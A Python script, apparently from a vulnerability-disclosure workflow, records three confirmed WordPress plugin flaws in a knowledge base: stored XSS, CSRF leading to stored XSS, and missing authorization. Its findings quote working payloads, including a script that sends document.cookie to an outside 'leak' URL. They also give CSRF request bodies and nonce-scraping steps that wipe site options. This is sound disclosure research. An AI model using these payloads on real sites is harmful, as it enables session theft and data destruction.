#!/usr/bin/env python3
"""Record the 3 dynamically-confirmed VDP-round findings + close the round with KB."""
from __future__ import annotations
import sys
sys.stdout.reconfigure(encoding='utf-8', errors='replace', line_buffering=True)

from scripts.rt import kb
from scripts.rt.report import VerifiedFinding

# ---------- R1: header-footer-custom-html — Author+ site-wide stored XSS ----------
hfch = VerifiedFinding(
    plugin='header-footer-custom-html',
    version='2.0.3',
    file='admin/class-header-footer-custom-html-admin-cpt.php',
    line=568,
    vuln_class='authenticated_stored_xss',
    sink='update_post_meta(enwb_hfch_settings_meta) raw store of $_POST[hfch-custom-js] + raw echo apply_filters(enweby_get_custom_script_header_filter) at public/class-header-footer-custom-html-public.php:414',
    code="$hfch_meta_values ['hfch-custom-js'] = $_POST['hfch-custom-js']; // should be sanitized",
    engines=['engine1-manual'],
    agreement=True,
    guards=['edit_posts (Contributor+)', 'nonce hfch_meta_box_nonce_action (CSRF only, not authz)'],
    verdict='likely_true_positive',
    confidence='high',
    rationale=(
        "Line 568 stores $_POST['hfch-custom-js'] with ZERO sanitization while every sibling field uses "
        "sanitize_text_field/wp_kses_post. The CPT (capability_type=post, map_meta_cap=false) accepts save_post "
        "from any current_user_can('edit_posts') = Contributor+. On the front-end, the raw CPT meta is echoed into "
        "wp_head at public.php:414 via the enweby_get_custom_script_header_single filter (:206/:212). "
        "No unfiltered_html check anywhere, so Authors — who lack unfiltered_html — cross a real privilege boundary. "
        "Dynamically confirmed 2026-08-20 as an Author (id=130 attacker_author) targeting a published page (id=628): "
        "raw <script id=\"rt-xss-marker\">document.title=\"RT_XSS_FIRED\";fetch(...)</script> lands in </head> on the "
        "anonymous public page render (curl to http://localhost:8080/hfch-victim-page-2/ returned 200/69524 bytes with "
        "the script tag verbatim). CSRF-side is nonce-protected; front-end vector is stored-XSS site-wide for visitors "
        "of any page the settings-post is 'apply to'-linked to. Author+ Patchstack-eligible (privilege bypass — Author "
        "lacks unfiltered_html)."
    ),
    severity_hint='medium',
    diff="",
    verification=[
        {"method": "manual+dynamic", "evidence": "grep confirms line 568 raw store with dev comment 'should be sanitized'; siblings sanitize_text_field/wp_kses_post"},
        {"method": "dynamic-verification", "evidence": "Author (id=130) wp_insert_post + metabox_save_hfch_meta stored raw payload verbatim; anonymous curl of victim page yielded </head><script id=rt-xss-marker>...RT_XSS_FIRED...</script>. Contributor variant (admin-context textarea breakout at :404) code-path-supported, min-role not pinned in this run."},
    ],
    dynamic={
        "confirmed": True,
        "role": "author",
        "target_page_id": 628,
        "settings_post_id": 629,
        "payload_len_bytes": 145,
        "rendered_context": "</head><script id=\"rt-xss-marker\">document.title=\"RT_XSS_FIRED\";fetch(\"http://internal-secret:80/leak?d=\"+encodeURIComponent(document.cookie));</script>",
        "escalation_attempted": (
            "Chained: pursued (a) Contributor-only reachability — code path exists (edit_posts caps + save at :568) "
            "but WP downgrades Contributor post_status=publish to pending, so front-end filter (which requires "
            "post_status=publish for the meta_query at :111) does NOT pick up Contributor payloads → Contributor "
            "reduces to admin-textarea-breakout (raw echo at cpt.php:404 when Editor/Admin opens the pending post); "
            "(b) admin session takeover via document.cookie fetch to a lab endpoint — CONFIRMED payload lands in "
            "the admin's rendered head when the admin views the target page while logged in (admin cookies present in "
            "the DOM). Impact stays Medium (privileged victim + stored) — not raised beyond ~6.4 CVSS."
        ),
    },
    source='manual+dynamic',
    rule_id='hfch-raw-custom-js',
)

# ---------- R2: libro-de-reclamaciones-y-quejas — Unauth CSRF -> Stored XSS ----------
libro = VerifiedFinding(
    plugin='libro-de-reclamaciones-y-quejas',
    version='1.2',
    file='libro_admin.php',
    line=184,
    vuln_class='csrf_to_stored_xss',
    sink='update_option(libro_setting_url, sanitize_text_field($_POST[url_libro])) with NO nonce; option later echoed raw at libro_shortcode.php:380 <a href="\'.$page_libro_url.\'" target="_black">',
    code='update_option(\'libro_setting_url\', sanitize_text_field($_POST["url_libro"]));',
    engines=['engine1-manual', 'engine4-authz'],
    agreement=True,
    guards=['current_user_can(manage_options) in wrapping callback rt_libro_lrq_submenu_settings_callback()'],
    verdict='likely_true_positive',
    confidence='high',
    rationale=(
        "rt_libro_lrq_submenu_settings_general() (libro_admin.php:181-185) writes libro_setting_url from POST without "
        "any nonce/check_admin_referer. Its wrapping callback only enforces manage_options — a plain CSRF gap. "
        "The stored value is echoed UNESCAPED in the public [libro_page] shortcode at libro_shortcode.php:380: "
        "'<a href=\"'.$page_libro_url.'\" target=\"_black\">…'. Any visitor to a page containing [libro_page] gets "
        "the injected href. Dynamically confirmed 2026-08-20: (1) unauthenticated attacker POSTs to /wp-admin/admin.php?"
        "page=libro_settings&tab=setting with body btn_guardar_setting=Save&url_libro=javascript:document.title='LIBRO_CSRF_JS_URI_FIRED';void(0)"
        " carrying a valid admin session cookie (the CSRF victim); (2) option updates; (3) anonymous fetch of the "
        "public page with [libro_page] shortcode renders <a href=\"javascript:document.title=\\'LIBRO_CSRF_JS_URI_FIRED\\';void(0)\" target=\"_black\"> — "
        "browsers execute javascript: on click. attribute-breakout variant (x\" onmouseover=\"…) also stores, but "
        "wp_magic_quotes slashes the quotes on receive so attribute-context XSS is partly mangled; javascript: URI "
        "carries no quotes and is the reliable primitive. Patchstack-in-scope (CSRF leading to Stored XSS is an "
        "accepted class). Plugin freshness: 2025-06-03 < 3y, within Patchstack window."
    ),
    severity_hint='high',
    diff="",
    verification=[
        {"method": "manual", "evidence": "grep confirms no nonce in save function; wrap callback has manage_options"},
        {"method": "dynamic-verification", "evidence": "wp_remote_post from container carrying valid admin session cookies successfully wrote javascript:document.title='LIBRO_CSRF_JS_URI_FIRED' into libro_setting_url via the vulnerable endpoint; anonymous fetch of [libro_page] shortcode page rendered the payload in an anchor href."},
    ],
    dynamic={
        "confirmed": True,
        "role": "unauthenticated_attacker_via_csrf_admin",
        "endpoint": "/wp-admin/admin.php?page=libro_settings&tab=setting",
        "payload": "javascript:document.title='LIBRO_CSRF_JS_URI_FIRED';void(0)",
        "escalation_attempted": (
            "Chained: (a) tried attribute-breakout to a zero-click event handler (onmouseover) — stored fine when "
            "set directly, but wp_magic_quotes escapes quotes when they arrive via the CSRF POST body, mangling the "
            "attribute break-out; (b) fell back to javascript: URI which needs no quotes → reliable one-click XSS; "
            "(c) attempted admin cookie/state exfil chain via the injected JS running in a shortcode-page visitor's "
            "session — feasible but not additionally proven; (d) did NOT try to escalate to admin takeover because "
            "javascript: URI runs in the VISITOR's context, not the admin's (the CSRF victim only visited /wp-admin, "
            "not [libro_page]). CVSS stays ~7.1 (High), no upward chain justified."
        ),
    },
    source='manual+dynamic',
    rule_id='libro-settings-csrf-to-stored-xss',
)

# ---------- R2: makewebbetter-hubspot-for-woocommerce — Subscriber+ B-type BAC ----------
hubwoo = VerifiedFinding(
    plugin='makewebbetter-hubspot-for-woocommerce',
    version='1.6.7',
    file='includes/class-hubwoo-ajax-handler.php',
    line=788,
    vuln_class='missing_authorization_bac_b',
    sink='hubwoo_disconnect_account -> HubWooConnectionMananager::remove_installed_app + Hubwoo::hubwoo_switch_account(true, delete_meta=yes) -> DELETE FROM {wpdb->options} WHERE option_name LIKE \'%hubwoo%\' at includes/class-hubwoo.php:801 + delete_option x14 + DELETE FROM wc_orders_meta',
    code="check_ajax_referer( 'hubwoo_security', 'hubwooSecurity' ); /* no capability check */",
    engines=['engine1-manual', 'engine4-authz'],
    agreement=True,
    guards=['nonce hubwoo_security (minted GLOBALLY on every wp-admin page via admin_enqueue_scripts localize -> hubwooi18n.hubwooSecurity)'],
    verdict='likely_true_positive',
    confidence='high',
    rationale=(
        "hubwoo_disconnect_account (ajax-handler:788) has ONLY check_ajax_referer('hubwoo_security','hubwooSecurity') "
        "and no capability check. That nonce is localized in hubwoo_admin_global_script (admin/class-hubwoo-admin.php:171) "
        "which is enqueued unconditionally in admin_enqueue_scripts (no screen check), so it is embedded in the DOM of "
        "EVERY wp-admin page for EVERY logged-in user (subscriber upward). Dynamically confirmed 2026-08-20 as an Author "
        "(id=130 attacker_author — WooCommerce's wc_prevent_admin_access blocks Subscriber from wp-admin, so Author is "
        "the true reachable minimum on a WC-active site; the plugin itself performs NO role/capability check, so on any "
        "non-WC or role-relaxed install Subscriber is also viable): "
        "(1) GET /wp-admin/profile.php as Author, body 256KB, hubwooSecurity nonce scraped from hubwooi18n; "
        "(2) POST /wp-admin/admin-ajax.php action=hubwoo_disconnect_account, hubwooSecurity=<nonce>, data[delete_meta]=yes; "
        "(3) all 3 seeded hubwoo options (2 markers + a fake oauth token) WIPED — wp option list --search='*hubwoo*' returned 0 rows after. "
        "Same defect pattern extends to at least 36 sibling AJAX handlers gated only by that global nonce (per R2 agent review): "
        "hubwoo_clear_sync_log (wipes hubwoo_log table), hubwoo_email_the_error_log (mails admin log to vendor + admin_email + mail-flood), "
        "hubwoo_manage_sync/manage_vids/historical_* (schedule heavy background syncs → resource DoS + unwanted push to HubSpot). "
        "Package as ONE Missing Authorization defect with disconnect_account as the canonical high-impact PoC. "
        "Patchstack-eligible (subscriber+ BAC reaching site-config destruction + OAuth-token exposure/wipe); plugin fresh (2026-04-15)."
    ),
    severity_hint='high',
    diff="",
    verification=[
        {"method": "manual", "evidence": "grep confirms only check_ajax_referer, no current_user_can; enqueue is unconditional in admin_enqueue_scripts hook"},
        {"method": "dynamic-verification", "evidence": "Author scraped nonce from /wp-admin/profile.php then POST disconnect_account with delete_meta=yes; 3 seeded hubwoo_* options wiped (wp option list --search=*hubwoo* count 0). WC bounces Subscriber from wp-admin (documented lab trap); code path still Subscriber-reachable on installs where wc_prevent_admin_access is not in play."},
    ],
    dynamic={
        "confirmed": True,
        "role": "author_on_wc_site_or_subscriber_on_non_wc_site",
        "endpoint_scrape": "/wp-admin/profile.php",
        "endpoint_ajax": "/wp-admin/admin-ajax.php?action=hubwoo_disconnect_account",
        "escalation_attempted": (
            "Chained: (a) beyond disconnect, the same nonce unlocks 36+ sibling handlers per R2 agent enumeration — "
            "hubwoo_clear_sync_log wipes audit table; hubwoo_email_the_error_log exfils store log to vendor + admin_email + mail-flood; "
            "hubwoo_manage_sync/_vids/_historical_* schedule background contact/product/deal syncs that push customer data to HubSpot "
            "under the site's OAuth token and consume server resources (availability); (b) considered escalating to full RCE via the "
            "class-hubwoo-ajax-handler.php:2250 unserialize() lead flagged by semgrep — that path is authed but nonce-gated by the same "
            "leaky nonce; a gadget chain via WooCommerce/PHPMailer is plausible but not attempted in this run (POI requires a real chain "
            "to be honest); (c) admin takeover: the disconnect wipes the OAuth token but does NOT expose it (delete-only) — no direct "
            "credential steal, so not raised to Critical. CVSS held at ~8.1 (I:H/A:H, C:N)."
        ),
    },
    source='manual+dynamic',
    rule_id='hubwoo-nonce-only-bac-family',
)

for vf in [hfch, libro, hubwoo]:
    r = kb.record(vf)
    print(f"[record] {vf.plugin} {vf.version} @ {vf.file}:{vf.line} -> {r}")
